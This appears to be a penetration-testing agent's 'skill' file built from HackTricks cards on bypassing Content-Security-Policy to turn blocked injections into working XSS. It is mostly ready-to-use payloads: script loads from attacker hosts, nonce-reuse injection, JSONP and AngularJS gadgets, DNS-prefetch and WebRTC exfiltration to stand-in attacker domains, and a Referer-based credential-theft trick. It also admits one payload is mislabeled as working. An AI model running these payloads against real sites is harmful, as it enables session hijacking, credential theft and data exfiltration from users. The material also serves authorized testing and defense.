---
name: csp-bypass
description: Content-Security-Policy bypass — turning a blocked injection into working XSS. Covers permissive directives (self + unsafe-inline), nonce reuse/prediction, JSONP and trusted-CDN script gadgets, base-uri and open-redirect hops, iframe/srcdoc tricks, and script-gadget frameworks (Angular, etc.). Triggers: a CSP header present but loose, a reflected/DOM injection currently stopped by CSP. Use when you already have an injection point but CSP prevents execution.
---

# csp-bypass — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_2 technique cards folded into this skill:_

- `content-security-policy-csp-bypass.md`
- `csp-bypass-self---unsafe-inline-with-iframes.md`

## Cross-references (full text lives in the sibling skill)

- `abusing-service-workers.md` — primary home: `xss` skill
- `chrome-cache-to-xss.md` — primary home: `xss` skill
- `dangling-markup-html-scriptless-injection.md` — primary home: `dangling-markup` skill
- `iframes-in-xss-and-csp.md` — primary home: `xss` skill
- `xss-information-exfiltration-payload.md` — primary home: `xss` skill

## Cards

<!-- card:content-security-policy-csp-bypass.md -->
### ▸ Content Security Policy (CSP) Bypass
*source: `methodology/cards/vuln/content-security-policy-csp-bypass.md`*

# Content Security Policy (CSP) Bypass

`pentesting-web/content-security-policy-csp-bypass/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/content-security-policy-csp-bypass/README.md)

> A CSP is only as strong as its weakest source; misconfigured or injectable policies (unsafe-inline/eval, wildcards, whitelisted CDN/JSONP/open-redirect endpoints, missing base-uri/object-src, file upload + 'self', policy injection, server quirks) let an attacker execute script or exfiltrate data despite the policy, turning a blocked XSS/HTML-injection into a working one.

## Fire when you see (fingerprints)
- Response header Content-Security-Policy or Content-Security-Policy-Report-Only present, or a <meta http-equiv='Content-Security-Policy'> tag in HTML
- script-src containing 'unsafe-inline' or 'unsafe-eval'
- Wildcards or broad schemes in script-src: *, https:, data:
- Whitelisted third-party domains known to host JSONP/exec/exfil gadgets: *.google.com, www.google.com, ajax.googleapis.com, cdnjs.cloudflare.com, *.cloudfront.net, *.amazonaws.com, *.azurewebsites.net, *.herokuapp.com, *.firebaseapp.com, *.facebook.com, *.jsdelivr.com, *.hotjar.com, www.youtube.com, accounts.google.com
- Missing object-src/default-src, or missing base-uri directive
- script-src 'self' combined with a user file-upload feature
- A request parameter reflected inside the CSP header value (policy injection candidate)
- strict-dynamic with a nonce + a trusted loader that imports URLs read from DOM attributes (e.g. link[rel=modulepreload][data-plugin-name])
- require-trusted-types-for 'script' present (Trusted Types) — check if Report-Only or has a permissive 'default' policy
- PHP backend (header() can be suppressed by warnings / buffer / max_input_vars quirks)
- form-action 'self' or absent on a login page with reflected HTML injection


## Detection
- Read the CSP from response headers (enforced vs Report-Only) and from meta tags; parse directives with csp-evaluator.withgoogle.com or cspvalidator.org
- Flag 'unsafe-inline'/'unsafe-eval', wildcards, and every whitelisted host — cross-check each host against JSONBee / known gadget lists
- Test whether a reflected parameter lands inside the policy declaration (policy injection); for Trusted Types, console-probe trustedTypes.defaultPolicy and trustedTypes.getPropertyType('div','innerHTML')
- For redirect bypass: look for open redirects on any allowlisted origin/path
- For base-uri: confirm page loads a script via relative path under a nonce (abuse <base>)
- Check for securitypolicyviolation event leakage and iframe csp attribute override possibilities


## Exploitation
- 'unsafe-inline': inject "/><script>alert(1);</script>
- 'unsafe-eval' / third-party CDN: load vulnerable AngularJS from cdnjs and run {{$eval.constructor('alert(1)')()}} or ng-csp class-name/ng-focus orderBy sandbox-escape gadgets; recaptcha main.min.js ng-controller gadget
- Wildcard/https:/data: script-src: <script src=https://attacker/evil.js> or <script src=data:text/javascript,alert(1337)>
- Missing object-src: <object data="data:text/html;base64,..."> or Flash charts.swf allowScriptAccess gadget
- File upload + 'self': upload picture.png.js (or a MIME-misinterpreted/polyglot file) then <script src=/uploads/picture.png.js>
- JSONP on whitelisted host: <script src=https://www.google.com/complete/search?client=chrome&q=x&callback=alert#1> or youtube/oembed/accounts.google.com revoke callback gadgets (JSONBee repo)
- Trusted third-party abuse: register on an allowlisted service (Facebook pixel fbq init/trackCustom, CloudFront/S3/Azure/Heroku/Firebase) to exec or exfiltrate
- base-uri missing: <base href=https://attacker.com/> hijacks a relative nonce'd script; also dangling-markup injection
- strict-dynamic trusted-loader hijack: inject <link rel=modulepreload data-plugin-name=probe href=//attacker/probe.js> so trusted bootstrap import()s attacker module (Discourse case; needs ACAO on module)
- nonce reuse: doc.defaultView.top.document.querySelector('[nonce]') to copy a live nonce onto an injected script
- form-action credential theft under strict CSP: inject GET login form, password manager autofills, submit to 'self' then <meta name=referrer content=unsafe-url>+<meta http-equiv=Refresh url=attacker> leaks creds in Referer; invisible full-page submit button for any-click
- Service Worker importScripts() is not limited by CSP


## Escalation
- Reflected/HTML injection -> script execution -> full XSS -> cookie/token theft or ATO despite CSP
- Data exfiltration under strict CSP with no external connect: location change, meta refresh, DNS prefetch (<link rel=dns-prefetch href=//DATA.attacker>), WebRTC ICE/STUN DNS leak (bypasses connect-src), CredentialsContainer FederatedCredential iconURL DNS, img-src * pixel exfil, Content-Security-Policy-Report-Only CRLF to leak script body
- CSP/iframe secret-URL leak: securitypolicyviolation blockedURI reveals redirect target; binary-search subdomain via toggling allowed img-src hosts
- Policy injection (Chrome): inject ;script-src-elem * / script-src-attr * to overwrite script-src and allow unsafe-inline; (Edge): inject ;_ to drop the entire policy
- CSP-restricting-CSP: tighten an allowed iframe's CSP (csp attribute or meta) to disable an anti-CSTI/sanitizer script, then exploit via prototype pollution/DOM clobbering
- Weak Trusted Types: Report-Only, or permissive 'default' policy returning input unchanged, or pass-through named policy / trusted-types * / 'allow-duplicates' -> reach DOM XSS sink


## Bypasses
- RPO (Relative Path Overwrite): <script src=https://example.com/scripts/react/..%2fangular%2fangular.js> — browser decodes %2f so server-path rules are bypassed
- Server-side redirect: whitelisted-path script-src bypassed because redirects ignore path (CSP2 4.2.2.3) — point to an open redirect on the allowed origin
- www.google.com/amp/s/example.com open redirect; any trusted endpoint with an open redirect becomes trusted-source bypass
- Bookmarklets (social-engineered drag/drop) execute in page context, bypassing CSP
- CVE-2020-6519: Chrome CSP bypass via javascript: iframe injecting a script element
- PHP header() suppression: >1000 GET params, response-buffer overload with warnings, or exceeding max_input_vars -> 'headers already sent' drops the CSP header
- SOME + 'self' + WordPress: /wp-json/wp/v2/users/1?_jsonp=... reflected JSONP enables Same-Origin-Method-Execution to run privileged same-origin endpoints
- Rewrite error page (open a long/error URL then rewrite its no-CSP body)


## Payloads
```
"/><script>alert(1);</script>  (unsafe-inline)
<script src=data:;base64,YWxlcnQoZG9jdW1lbnQuZG9tYWluKQ==></script>  (unsafe-eval)
"><script src=https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.0.8/angular.js></script><div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>
"><script src="https://www.google.com/complete/search?client=chrome&q=hello&callback=alert#1"></script>  (JSONP)
<script src=https://example.com/scripts/react/..%2fangular%2fangular.js></script>  (RPO)
<base href="https://www.attacker.com/"/>  (missing base-uri)
<img src=x ng-on-error='doc=$event.target.ownerDocument;a=doc.defaultView.top.document.querySelector("[nonce]");b=doc.createElement("script");b.src="//example.com/evil.js";b.nonce=a.nonce;doc.body.appendChild(b)'/>  (nonce reuse)
?x=%3Bscript-src-elem+*&y=<script src=...>  (Chrome policy injection) ; ?x=;_  (Edge policy drop)
<link rel=dns-prefetch href=//SECRET.attacker.ch>  (DNS exfil)
new RTCPeerConnection({iceServers:[{urls:'stun:LEAK.dnsbin'}]})  (WebRTC exfil)
<link rel=modulepreload data-plugin-name=probe href=https://attacker.example/probe.js>  (strict-dynamic loader hijack)
<script src="/uploads/picture.png.js"></script>  (file upload + self)
```


## Tools
- csp-evaluator.withgoogle.com
- cspvalidator.org
- JSONBee (github.com/zigoo0/JSONBee) ready JSONP CSP-bypass endpoints
- csper.io (auto-generate a candidate CSP)
- polyglot-database (github.com/Polydet/polyglot-database) for upload polyglots


## Notes
- 'unsafe-eval' data: script note in the page is flagged by HackTricks as 'not working' (issue #653); the unsafe-eval payload shown is the working alternative.
- 'Lack of object-src and default-src' and some older vectors are marked 'no longer working' — verify current browser behavior before relying on them.
- Trusted Types only covers DOM XSS sinks; server-reflected/stored markup still needs script-src — so Trusted Types is not a substitute for a strong script-src.
- form-action is NOT covered by default-src; a missing form-action still allows credential-form exfil tricks.
- DNS-prefetch exfil reportedly does not work in headless browsers (bots).
- The real fix for the credential-theft form trick is fixing the HTML injection; CSP tightening is only defense-in-depth.


## Related
- pentesting-web/content-security-policy-csp-bypass/csp-bypass-self-+-unsafe-inline-with-iframes.md
- pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md
- pentesting-web/xss-cross-site-scripting/abusing-service-workers.md
- pentesting-web/xss-cross-site-scripting/some-same-origin-method-execution.md
- pentesting-web/dangling-markup-html-scriptless-injection
- pentesting-web/cache-deception (unkeyed-cookie reflection feeding injected markup)
- Trusted Types / DOM XSS
- prototype pollution & DOM clobbering



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Cross-site TIMING oracle under img-src * (iframe time attack): raw shows a full blind-SQLi extraction primitive that measures page load time via performance.now()/iframe onload to exfiltrate a secret char-by-char when page CONTENT cannot be read and connect-src is blocked. Card collapses all img-src * cases into 'pixel exfil' and omits the timing-oracle variant entirely. Card should add: when you cannot read response content, use load-time timing (sleep-based SQLi + iframe onload diff) as a blind exfil channel.
- JS-in-image execution via 'unsafe-inline' + img-src *: raw describes embedding JS inside an image (e.g. upload crafted PNG to an allowed image host like Twitter), then using unsafe-inline XSS to load the image, extract and eval the embedded JS (secjuice technique). Card only lists polyglots under 'file upload + self' for loading a .js; it does not capture the distinct unsafe-inline+img-src* 'hide JS in a whitelisted-host image and re-execute' bypass.

**Accuracy / corrections:**
- Card payload line '<script src=data:;base64,...></script> (unsafe-eval)' mislabels the vector — in the raw this payload sits under the 'unsafe-eval' heading but raw flags that whole data: approach as 'not working' (issue #653). The card's own Notes correctly say the data: note is flagged not-working, but the Payloads block still presents it as the working unsafe-eval payload, which is internally contradictory.

---

<!-- card:csp-bypass-self---unsafe-inline-with-iframes.md -->
### ▸ CSP Bypass via 'self' + 'unsafe-inline' with Iframes
*source: `methodology/cards/vuln/csp-bypass-self---unsafe-inline-with-iframes.md`*

# CSP Bypass via 'self' + 'unsafe-inline' with Iframes

`pentesting-web/content-security-policy-csp-bypass/csp-bypass-self-+-unsafe-inline-with-iframes.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/content-security-policy-csp-bypass/csp-bypass-self-+-unsafe-inline-with-iframes.md)

> When CSP allows 'self' and 'unsafe-inline' but no 'unsafe-eval', an attacker with inline-code execution loads a same-origin non-HTML/error response in an iframe to get a less-restricted child document and inject an external script.

## Fire when you see (fingerprints)
- Response header Content-Security-Policy: default-src 'self' 'unsafe-inline'
- script-src absent (so default-src is the fallback)
- 'unsafe-eval' absent (eval/setTimeout-string blocked)
- Attacker already has inline JS execution in the protected parent but needs to load an external script
- Same-origin static resources (robots.txt, favicon.ico, CSS) served without their own CSP
- nginx or reverse proxy returning same-origin error pages without CSP


## Detection
- Frame a same-origin text/image/static resource and test whether frame.contentDocument is accessible from the parent
- Frame a same-origin error document and test DOM access
- Confirm the framed child response carries no CSP of its own and stays same-origin


## Exploitation
- Create an iframe pointing at a same-origin resource rendered as a document (robots.txt, favicon.ico, bootstrap.min.css), onload append a <script src=//attacker/csp.js> to frame.contentDocument.head
- Via errors: frame /%2e%2e%2f or a 20000-char URL to induce an nginx error page with no CSP
- Via cookie bloat: set several 4000-byte cookies then frame / to trigger a request-too-large error page, then inject script into it


## Escalation
- Loaded external script runs in a same-origin context, defeating the script-src restriction
- Attach frame.onload handler BEFORE setting frame.src on error-based variants so the child is loaded before modification


## Bypasses
- Static resource framed as document → child inherits no CSP → inject external script
- nginx error page (path traversal %2e%2e%2f) as unprotected child document
- Overlong-URL error page
- Oversized-cookie error page


## Payloads
```
frame=document.createElement('iframe'); frame.onload=()=>{s=document.createElement('script');s.src='//example.com/csp.js';frame.contentDocument.head.appendChild(s)}; frame.src='/css/bootstrap.min.css'; document.body.appendChild(frame)
frame.src='/%2e%2e%2f'
frame.src='/'+'A'.repeat(20000)
for(i=0;i<5;i++)document.cookie=i+'='+'a'.repeat(4000)
```


## Notes
- Behavior is content-type-, header-, and browser-dependent — verify on the exact target, not universal
- Remember to clear test cookies (Max-Age=0) after the cookie-bloat variant


## Related
- pentesting-web/content-security-policy-csp-bypass
- iframe sandbox / same-origin DOM access

---

